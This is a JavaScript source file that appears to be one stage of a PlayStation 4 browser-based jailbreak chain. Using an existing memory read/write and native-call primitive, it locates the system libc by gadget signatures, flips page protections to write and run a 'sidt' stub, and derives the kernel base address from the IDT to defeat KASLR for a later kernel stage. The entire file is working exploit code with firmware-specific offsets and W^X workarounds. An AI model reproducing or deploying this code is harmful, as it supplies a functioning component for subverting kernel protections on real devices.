/*
 * kbase_leak.js — kernel .text base leak that does not touch the dead
 * knote UAF.
 *
 * The only unprivileged instruction that names a kernel address is
 * `sidt`.  It is not privileged (CPL>0 may execute it) and Sony cannot
 * sanitise it.  We run a four byte stub
 *
 *      0f 01 0f    sidt [rdi]
 *      c3          ret
 *
 * from the unused, executable tail of libSceLibcInternal, hand it a
 * userland buffer through the host's native-call primitive, and read the
 * 10 byte IDTR image back.  The IDT sits at a fixed RVA inside the
 * kernel image, so
 *
 *      kbase = idtr.base - IDT_RVA
 *
 * and that is the whole leak.  No kernel read, no UAF, no ROP.
 *
 * The IDT RVA is firmware data.  For 14.00/14.02 the kernel's per-CPU
 * block puts the GDT at 0x21c0000 and the IDT at GDT+0x1a00, i.e.
 * 0x21c1a00 (measured from kernel_1402.bin: the IDT descriptor is built
 * in 0x170436 from [0x21ccc10]+0x1a00 and the fill loop at 0x16d0aa
 * writes 256 gates at [0x1a41548]).  prison0/rootvnode/QAFlags are
 * byte-identical between 14.02 and 14.04, so the same block is used
 * here.  If a future build moves it, the low 14 bits of the IDTR base
 * are mirrored onto the configured RVA, and the result is logged so the
 * value can be corrected from one run.
 */

import { int64 } from "./int64.js";

/* libc's unused executable tail: afterglow uses the same room for its
 * ring-0 bodies.  It is executable and no ELF claims it. */
const LIBC_ROOM = 0x130730;
const LIBC_ROOM_END = 0x131000;

function bigOf(v) {
  return (BigInt(v.hi >>> 0) << 32n) | BigInt(v.low >>> 0);
}

function i64(b) {
  b = BigInt(b);
  return new int64(Number(b & 0xffffffffn) >>> 0, Number((b >> 32n) & 0xffffffffn) >>> 0);
}

function alloc(ctx, size) {
  const ab = new ArrayBuffer(size);
  const u8 = new Uint8Array(ab);
  const dv = new DataView(ab);
  ctx.keepAlive.push(ab, u8, dv);
  return { ab: ab, u8: u8, dv: dv, addr: ctx.bufAddr(ab) };
}

function moduleName(info) {
  let s = "";
  for (let i = 8; i < 0x100 && info.u8[i] !== 0; i++) s += String.fromCharCode(info.u8[i]);
  return s;
}

/* Same 48 c7 c0 <nr> 49 89 ca 0f 05 scan the host uses, but independent
 * of SYS so adding a diagnostic syscall never makes the host's
 * syscall-page check fail. */
function stubFor(ctx, num) {
  if (ctx.stubAddr && ctx.stubAddr.has(num)) return ctx.stubAddr.get(num);
  const base = ctx.libkernelBase;
  if (!base) return null;
  for (let o = 0; o < 0x200000; o += 16) {
    const q = ctx.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
    const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
    if (n === num) {
      if (ctx.stubAddr) ctx.stubAddr.set(num, base.add32(o));
      return base.add32(o);
    }
  }
  return null;
}

function sc(ctx) {
  const args = Array.prototype.slice.call(arguments, 1);
  const num = args.shift();
  const stub = stubFor(ctx, num);
  if (!stub) throw new Error("kbase_leak: no stub for syscall " + num);
  return ctx.callAddr(stub, args);
}

function qAt(buf, off) {
  return (BigInt(buf.dv.getUint32(off + 4, true) >>> 0) << 32n) |
         BigInt(buf.dv.getUint32(off, true) >>> 0);
}

function bytesAt(ctx, addr, want) {
  const at = i64(addr);
  try {
    for (let i = 0; i < want.length; i++) {
      if ((ctx.p.read1(at.add32(i)) & 0xff) !== want[i]) return false;
    }
    return true;
  } catch (e) {
    return false;
  }
}

/* afterglow's browser fallback: walk kern.proc.pid with KERN_PROC_VMMAP
 * and identify libc by two gadget patterns.  On 14.04 the dynlib info
 * struct does not carry the base, so this is the path that actually
 * works in the browser. */
function findLibByShape(ctx, log) {
  const HOST_LAST = 0x131000;
  const PIVOT_RVA = 0xd2812;
  const MEMCPY_RVA = 0x26ad0;
  const pivot = [0x48, 0x8b, 0x67, 0x38, 0x5f, 0xc3];
  const memcpy = [0x55, 0x48, 0x89, 0xe5, 0x48, 0x89, 0xf8];

  let pid = 0;
  try { pid = sc(ctx, 20).i32; } catch (e) { }
  if (pid <= 0) { log("HX-KBASE", "vmmap: getpid failed"); return null; }

  log("HX-KBASE", "vmmap: sizing (pid " + pid + ")");
  const mib = alloc(ctx, 16);
  mib.dv.setInt32(0, 1, true);   /* CTL_KERN */
  mib.dv.setInt32(4, 14, true);  /* KERN_PROC */
  mib.dv.setInt32(8, 32, true);  /* KERN_PROC_VMMAP */
  mib.dv.setInt32(12, pid, true);

  const len = alloc(ctx, 8);
  len.dv.setUint32(0, 0, true);
  len.dv.setUint32(4, 0, true);
  let rv = sc(ctx, 202, mib.addr, 4, 0, len.addr, 0, 0).i32;
  const need = len.dv.getUint32(0, true);
  log("HX-KBASE", "vmmap: sizing rv=" + rv + " need=" + need);
  if (rv !== 0 || !need) {
    return null;
  }

  let buf;
  try {
    buf = alloc(ctx, need + 0x8000);
  } catch (e) {
    log("HX-KBASE", "vmmap buffer allocation failed: " + (e.message || e));
    return null;
  }
  len.dv.setUint32(0, need + 0x8000, true);
  len.dv.setUint32(4, 0, true);
  rv = sc(ctx, 202, mib.addr, 4, buf.addr, len.addr, 0, 0).i32;
  const used = Math.min(len.dv.getUint32(0, true) || 0, buf.u8.length);
  log("HX-KBASE", "vmmap: read rv=" + rv + " used=" + used);
  if (rv !== 0 || !used) {
    return null;
  }

  let off = 0, entries = 0, big = 0;
  while (off + 8 <= used) {
    const size = buf.dv.getInt32(off, true);
    if (size <= 0 || off + size > used) break;
    entries++;
    const start = qAt(buf, off + 8);
    const stop = qAt(buf, off + 16);
    const span = stop > start ? stop - start : 0n;
    if (start > 0xffffffffn && (start & 0x3fffn) === 0n && span >= BigInt(HOST_LAST)) {
      big++;
      if (bytesAt(ctx, start + BigInt(PIVOT_RVA), pivot) &&
          bytesAt(ctx, start + BigInt(MEMCPY_RVA), memcpy)) {
        log("HX-KBASE", "libc=" + start.toString(16) +
            " (vmmap, " + entries + " entries, " + big + " large)");
        return { base: i64(start), baseBig: start, room: start + BigInt(LIBC_ROOM) };
      }
    }
    off += size;
  }
  log("HX-KBASE", "vmmap: no mapping carried the libc gadget shape (" +
      big + " of " + entries + " large enough)");
  return null;
}

/* dynlib_get_list / dynlib_get_info.  The same anchors afterglow uses:
 * the name sits at +8, the base at +0x108 in a game process, and the
 * browser leaves it elsewhere in the struct, so fall back to the only
 * 16 KiB-aligned userland pointers in it. */
export function findLibc(ctx, log) {
  /* Escape hatch for a libc build whose pivot moved: ?libc=0x... */
  const forced = ctx.params && ctx.params.get && ctx.params.get("libc");
  if (forced) {
    try {
      const b = BigInt(forced);
      log("HX-KBASE", "libc forced from ?libc=0x" + b.toString(16));
      return { base: i64(b), baseBig: b, room: b + BigInt(LIBC_ROOM) };
    } catch (e) { /* fall through */ }
  }

  /* Do not scan 2 MiB of libkernel for 592/593.  The host's SYS table
     does not include them, and on 14.04 the browser's dynlib info does
     not carry the base anyway.  vmmap is the path that works. */
  const haveDyn = ctx.stubAddr && ctx.stubAddr.has(592) && ctx.stubAddr.has(593);
  if (!haveDyn) {
    log("HX-KBASE", "dynlib stubs not in host map; using vmmap");
    return findLibByShape(ctx, log);
  }
  const listStub = ctx.stubAddr.get(592);
  const infoStub = ctx.stubAddr.get(593);

  const list = alloc(ctx, 4 * 0x300);
  const count = alloc(ctx, 8);
  count.dv.setUint32(0, 0, true);
  count.dv.setUint32(4, 0, true);
  const rv = ctx.callAddr(listStub, [list.addr, 0x300, count.addr]).i32;
  if (rv !== 0) {
    log("HX-KBASE", "dynlib_get_list rv=" + rv);
    return null;
  }
  const n = count.dv.getUint32(0, true);
  if (!n) {
    log("HX-KBASE", "dynlib list empty");
    return null;
  }

  const info = alloc(ctx, 0x160);
  for (let i = 0; i < n; i++) {
    info.u8.fill(0);
    info.dv.setUint32(0, 0x160, true);
    const handle = list.dv.getUint32(i * 4, true);
    if (ctx.callAddr(infoStub, [handle, info.addr]).i32 !== 0) continue;
    const nm = moduleName(info);
    if (nm !== "libSceLibcInternal.sprx") continue;

    /* Collect every 16 KiB-aligned userland candidate: +0x108 is the
       usual slot in a game process, but the browser leaves the segment
       array elsewhere.  Do not use `|` for the base: bit 31 is set and
       JS bitwise operators would turn it into a negative int32. */
    const cands = [];
    const push = (lo, hi, at) => {
      const b = (lo >>> 0) + hi * 0x100000000;
      if (!b) return;
      if (cands.some((c) => c.base === b)) return;
      cands.push({ base: b, at: at });
    };
    push(info.dv.getUint32(0x108, true), info.dv.getUint32(0x10c, true), "+0x108");
    for (let o = 8; o + 8 <= 0x160; o += 8) {
      const lo = info.dv.getUint32(o, true);
      const hi = info.dv.getUint32(o + 4, true);
      if (!lo && !hi) continue;
      if (hi > 0x40) continue;
      if ((lo & 0x3fff) !== 0) continue;
      push(lo, hi, "+0x" + o.toString(16));
    }

    /* The real libc base carries the pivot gadget; this is the same
       check afterglow makes before it uses the tail. */
    const pivot = [0x48, 0x8b, 0x67, 0x38, 0x5f, 0xc3];
    for (const c of cands) {
      const at = i64(c.base).add32(0xd2812);
      let same = true;
      try {
        for (let i = 0; i < pivot.length; i++) {
          if ((ctx.p.read1(at.add32(i)) & 0xff) !== pivot[i]) { same = false; break; }
        }
      } catch (e) { same = false; }
      if (same) {
        log("HX-KBASE", "libc=" + c.base.toString(16) + " (" + c.at + ", pivot OK)");
        return { base: i64(c.base), baseBig: BigInt(c.base), room: BigInt(c.base) + BigInt(LIBC_ROOM) };
      }
    }

    if (!cands.length) {
      log("HX-KBASE", "libc found but no base in info struct; trying vmmap");
    } else {
      log("HX-KBASE", "none of the " + cands.length +
          " libc candidates carried the pivot; trying vmmap");
    }
    return findLibByShape(ctx, log);
  }
  log("HX-KBASE", "libSceLibcInternal is not in the module list (" + n +
      " handles); trying vmmap");
  return findLibByShape(ctx, log);
}

/* Run `sidt` from the libc tail and return { idtBase, kbase, rva, ... }.
 * Every original byte is restored before returning.  `knownLibc` is the
 * base afterglow already resolved before its leak failed; it is used
 * only after the pivot bytes confirm it. */
export function sidtLeak(ctx, off, log, knownLibc) {
  let lib = null;
  if (knownLibc) {
    const b = typeof knownLibc === "bigint" ? knownLibc : bigOf(knownLibc);
    const pivot = [0x48, 0x8b, 0x67, 0x38, 0x5f, 0xc3];
    if (b && bytesAt(ctx, b + 0xd2812n, pivot)) {
      lib = { base: i64(b), baseBig: b, room: b + BigInt(LIBC_ROOM) };
      log("HX-KBASE", "libc from afterglow=0x" + b.toString(16) + " (pivot OK)");
    } else {
      log("HX-KBASE", "afterglow libc did not carry the pivot; probing normally");
    }
  }
  if (!lib) lib = findLibc(ctx, log);
  if (!lib) return null;

  const room = lib.base.add32(LIBC_ROOM);
  const roomBig = lib.baseBig + BigInt(LIBC_ROOM);
  log("HX-KBASE", "sidt: room=0x" + roomBig.toString(16) + " (saving tail)");

  /* The libc tail is usually RX.  On PS4 W^X is enforced, so make it RW,
     write the four byte stub, then make it RX again.  RWX (7) is refused
     before the kernel patch; RW/RX individually are not. */
  const pageBig = roomBig & ~0x3fffn;
  const page = i64(pageBig);
  let rw = -1;
  try { rw = sc(ctx, 74, page, 0x4000, 3).i32; } catch (e) { rw = -2; }
  log("HX-KBASE", "sidt: mprotect RW rc=" + rw);
  if (rw !== 0) {
    log("HX-KBASE", "sidt: tail page is not writable; not writing (would fault)");
    return null;
  }

  const saved = [];
  try {
    for (let i = 0; i < 16; i++) saved.push(ctx.p.read1(room.add32(i)) & 0xff);
  } catch (e) {
    log("HX-KBASE", "sidt: tail is not readable: " + (e.message || e));
    return null;
  }

  /* sidt [rdi] ; ret */
  const code = [0x0f, 0x01, 0x0f, 0xc3];
  try {
    for (let i = 0; i < code.length; i++) ctx.p.write1(room.add32(i), code[i]);
  } catch (e) {
    log("HX-KBASE", "sidt: tail is not writable: " + (e.message || e));
    return null;
  }
  let wrote = true;
  for (let i = 0; i < code.length; i++) {
    if ((ctx.p.read1(room.add32(i)) & 0xff) !== code[i]) { wrote = false; break; }
  }
  log("HX-KBASE", "sidt: write " + (wrote ? "OK" : "did not stick") + "; calling");
  if (!wrote) {
    try { for (let i = 0; i < 16; i++) ctx.p.write1(room.add32(i), saved[i]); } catch (e) {}
    return null;
  }

  let rx = -1;
  try { rx = sc(ctx, 74, page, 0x4000, 5).i32; } catch (e) { rx = -2; }
  log("HX-KBASE", "sidt: mprotect RX rc=" + rx);
  if (rx !== 0) {
    try { rx = sc(ctx, 74, page, 0x4000, 7).i32; } catch (e) { rx = -2; }
    log("HX-KBASE", "sidt: mprotect RWX rc=" + rx);
    if (rx !== 0) {
      try { for (let i = 0; i < 16; i++) ctx.p.write1(room.add32(i), saved[i]); } catch (e) {}
      log("HX-KBASE", "sidt: cannot make the tail executable again; not calling");
      return null;
    }
  }

  const out = alloc(ctx, 16);
  out.u8.fill(0);
  let threw = null;
  try {
    ctx.callAddr(room, [out.addr]);
    log("HX-KBASE", "sidt: returned");
  } catch (e) {
    threw = e;
  }

  /* restore the tail before anything else can look at it */
  try { for (let i = 0; i < 16; i++) ctx.p.write1(room.add32(i), saved[i]); } catch (e) {}

  if (threw) {
    log("HX-KBASE", "sidt stub threw: " + (threw.message || threw));
    return null;
  }

  const limit = out.u8[0] | (out.u8[1] << 8);
  let idt = 0n;
  for (let i = 9; i >= 2; i--) idt = (idt << 8n) | BigInt(out.u8[i]);

  if (idt === 0n || (idt >> 48n) !== 0xffffn) {
    log("HX-KBASE", "idtr base not canonical: 0x" + idt.toString(16));
    return null;
  }

  const forcedIdt = ctx.params && ctx.params.get && ctx.params.get("idt");
  let rva = forcedIdt || (off && off.k_idt_base);
  let rvaBig;
  if (forcedIdt) {
    try {
      rvaBig = BigInt(forcedIdt);
      log("HX-KBASE", "idtr rva forced from ?idt=0x" + rvaBig.toString(16));
    } catch (e) {
      rvaBig = 0x21c1a00n;
      log("HX-KBASE", "bad ?idt value; using 0x21c1a00");
    }
  } else if (rva === undefined) {
    rvaBig = 0x21c1a00n;
    log("HX-KBASE", "no k_idt_base for this firmware; using 14.02-derived 0x21c1a00");
  } else {
    rvaBig = BigInt(rva);
  }

  /* The kernel base is 16 KiB aligned, so the low 14 bits of the IDTR
   * base are the low 14 bits of the IDT RVA.  If the table entry is
   * stale, mirror them instead of producing an unaligned base. */
  const low = idt & 0x3fffn;
  if ((rvaBig & 0x3fffn) !== low) {
    const fixed = (rvaBig & ~0x3fffn) | low;
    log("HX-KBASE", "idtr offset 0x" + low.toString(16) +
        " -> idt rva 0x" + fixed.toString(16) + " (was 0x" + rvaBig.toString(16) + ")");
    rvaBig = fixed;
  }

  const kbase = idt - rvaBig;
  /* Canonical, in the kernel image window, on the 16 KiB grid.  This is
     what separates a genuinely slid image from the fixed direct-map IDT:
     a dmap base such as 0xffffffff2ec00000 minus the RVA is not
     canonical and is rejected here instead of being fed to stage4. */
  if ((kbase >> 48n) !== 0xffffn ||
      (kbase >> 32n) !== 0xffffffffn ||
      kbase < 0xffffffff80000000n ||
      kbase >= 0xffffffffe0000000n ||
      (kbase & 0x3fffn) !== 0n) {
    log("HX-KBASE", "rejected implausible base 0x" + kbase.toString(16) +
        " (idtr may be the fixed direct-map alias; idt rva needs review)");
    return null;
  }

  log("HX-KBASE",
      "idtr=0x" + idt.toString(16) +
      " limit=0x" + limit.toString(16) +
      " rva=0x" + rvaBig.toString(16) +
      " kbase=0x" + kbase.toString(16));

  return {
    idtBase: idt,
    idtBaseI64: i64(idt),
    kbase: kbase,
    kbaseI64: i64(kbase),
    idtRva: rvaBig,
    libBase: lib.baseBig,
    room: lib.room,
    limit: limit,
  };
}

export { LIBC_ROOM, LIBC_ROOM_END, bigOf, i64, alloc };
